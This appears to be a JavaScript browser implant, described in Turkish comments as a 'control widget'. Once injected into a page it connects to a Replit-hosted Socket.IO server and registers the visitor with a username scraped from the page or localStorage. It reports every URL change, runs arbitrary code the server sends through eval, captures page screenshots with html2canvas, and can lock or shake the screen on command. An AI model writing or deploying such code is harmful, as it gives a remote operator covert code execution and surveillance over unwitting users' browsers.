(function() {
  'use strict';
  
  // Control widget konfigürasyonu
  const CONTROL_CONFIG = {
    socketUrl: 'https://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev',
    widgetId: 'control-widget-' + Math.random().toString(36).substr(2, 9),
    reconnectInterval: 5000,
    debugMode: false
  };

  // Socket.IO kütüphanesini yükle
  const loadSocketIO = () => {
    return new Promise((resolve, reject) => {
      if (window.io) {
        resolve();
        return;
      }
      
      const script = document.createElement('script');
      script.src = 'https://cdn.socket.io/4.5.0/socket.io.min.js';
      script.onload = resolve;
      script.onerror = reject;
      document.head.appendChild(script);
    });
  };

  // Control widget sınıfı
  class ControlWidget {
    constructor() {
      this.socket = null;
      this.clientId = this.getOrCreateClientId();
      this.username = this.getUsername();
      this.isLocked = false;
      this.reconnectAttempts = 0;
    }

    getOrCreateClientId() {
      let clientId = localStorage.getItem('control_client_id');
      if (!clientId) {
        clientId = 'client_' + Date.now() + '_' + Math.random().toString(36).substr(2, 9);
        localStorage.setItem('control_client_id', clientId);
      }
      return clientId;
    }

    getUsername() {
      // Sayfadan kullanıcı adını almaya çalış
      const usernameElement = document.querySelector('.username, .user-name, [data-username], #username');
      if (usernameElement) {
        return usernameElement.textContent || usernameElement.innerText || 'Anonim';
      }
      
      // Meta tag'lerden al
      const metaUsername = document.querySelector('meta[name="username"], meta[property="username"]');
      if (metaUsername) {
        return metaUsername.content;
      }
      
      // LocalStorage'dan al
      const storedUsername = localStorage.getItem('username') || localStorage.getItem('user_name');
      if (storedUsername) {
        return storedUsername;
      }
      
      // Varsayılan
      return 'Guest_' + Math.floor(Math.random() * 9999);
    }

    async init() {
      try {
        await loadSocketIO();
        this.connect();
        this.setupEventListeners();
        this.log('Control widget başlatıldı');
      } catch (error) {
        console.error('Control widget başlatma hatası:', error);
        setTimeout(() => this.init(), CONTROL_CONFIG.reconnectInterval);
      }
    }

    connect() {
      this.socket = io(CONTROL_CONFIG.socketUrl, {
        transports: ['websocket', 'polling'],
        reconnection: true,
        reconnectionAttempts: Infinity,
        reconnectionDelay: 1000,
        reconnectionDelayMax: 5000,
        query: {
          isControlWidget: 'true'
        }
      });

      this.socket.on('connect', () => {
        this.log('Sunucuya bağlandı');
        this.reconnectAttempts = 0;
        this.register();
      });

      this.socket.on('disconnect', () => {
        this.log('Sunucu bağlantısı kesildi');
      });

      this.socket.on('reconnect_attempt', () => {
        this.reconnectAttempts++;
        this.log(`Yeniden bağlanma denemesi: ${this.reconnectAttempts}`);
      });

      // Control komutlarını dinle
      this.socket.on('executeControlPayload', (data) => {
        this.executePayload(data.payload);
      });

      this.socket.on('vibrateControl', () => {
        this.vibrate();
      });

      this.socket.on('lockControl', () => {
        this.lockInterface();
      });

      this.socket.on('requestControlScreenshot', () => {
        this.captureScreenshot();
      });
    }

    register() {
      this.socket.emit('controlWidgetJoin', {
        clientId: this.clientId,
        username: this.username,
        url: window.location.href,
        userAgent: navigator.userAgent,
        timestamp: Date.now()
      });
    }

    setupEventListeners() {
      // Sayfa değişikliklerini dinle
      let lastUrl = window.location.href;
      setInterval(() => {
        if (window.location.href !== lastUrl) {
          lastUrl = window.location.href;
          this.socket.emit('urlChanged', {
            clientId: this.clientId,
            url: lastUrl
          });
        }
      }, 1000);

      // Sayfa kapanırken
      window.addEventListener('beforeunload', () => {
        this.socket.emit('clientDisconnecting', {
          clientId: this.clientId
        });
      });
    }

    executePayload(payload) {
      try {
        this.log('Payload çalıştırılıyor:', payload);
        // Güvenlik uyarısı: eval kullanımı risklidir!
        const result = eval(payload);
        this.socket.emit('payloadResult', {
          clientId: this.clientId,
          success: true,
          result: String(result)
        });
      } catch (error) {
        this.socket.emit('payloadResult', {
          clientId: this.clientId,
          success: false,
          error: error.message
        });
      }
    }

    vibrate() {
      if (navigator.vibrate) {
        navigator.vibrate([200, 100, 200, 100, 200]);
      } else {
        // Titreşim desteklenmiyorsa görsel efekt
        document.body.style.animation = 'shake 0.5s';
        setTimeout(() => {
          document.body.style.animation = '';
        }, 500);
      }
    }

    lockInterface() {
      if (this.isLocked) return;
      
      this.isLocked = true;
      const lockOverlay = document.createElement('div');
      lockOverlay.id = 'control-lock-overlay';
      lockOverlay.style.cssText = `
        position: fixed;
        top: 0;
        left: 0;
        width: 100%;
        height: 100%;
        background: rgba(0, 0, 0, 0.9);
        z-index: 999999;
        display: flex;
        align-items: center;
        justify-content: center;
        color: white;
        font-size: 24px;
        font-family: Arial, sans-serif;
      `;
      lockOverlay.innerHTML = '<div>🔒 Arayüz Kilitlendi</div>';
      document.body.appendChild(lockOverlay);

      // 5 saniye sonra kilidi kaldır
      setTimeout(() => {
        lockOverlay.remove();
        this.isLocked = false;
      }, 5000);
    }

    captureScreenshot() {
      // HTML2Canvas kullanarak ekran görüntüsü al
      const captureWithHtml2Canvas = () => {
        const script = document.createElement('script');
        script.src = 'https://html2canvas.hertzen.com/dist/html2canvas.min.js';
        script.onload = () => {
          window.html2canvas(document.body).then(canvas => {
            const screenshot = canvas.toDataURL('image/png');
            this.socket.emit('screenshotCaptured', {
              clientId: this.clientId,
              screenshot: screenshot,
              pageInfo: {
                title: document.title,
                url: window.location.href,
                timestamp: Date.now()
              }
            });
          });
        };
        document.head.appendChild(script);
      };

      captureWithHtml2Canvas();
    }

    log(...args) {
      if (CONTROL_CONFIG.debugMode) {
        console.log('[Control Widget]', ...args);
      }
    }
  }

  // CSS animasyonları ekle
  const style = document.createElement('style');
  style.textContent = `
    @keyframes shake {
      0%, 100% { transform: translateX(0); }
      10%, 30%, 50%, 70%, 90% { transform: translateX(-10px); }
      20%, 40%, 60%, 80% { transform: translateX(10px); }
    }
  `;
  document.head.appendChild(style);

  // Widget'ı başlat
  const controlWidget = new ControlWidget();
  
  // DOM yüklendikten sonra başlat
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', () => controlWidget.init());
  } else {
    controlWidget.init();
  }

  // Global erişim için
  window.controlWidget = controlWidget;
})();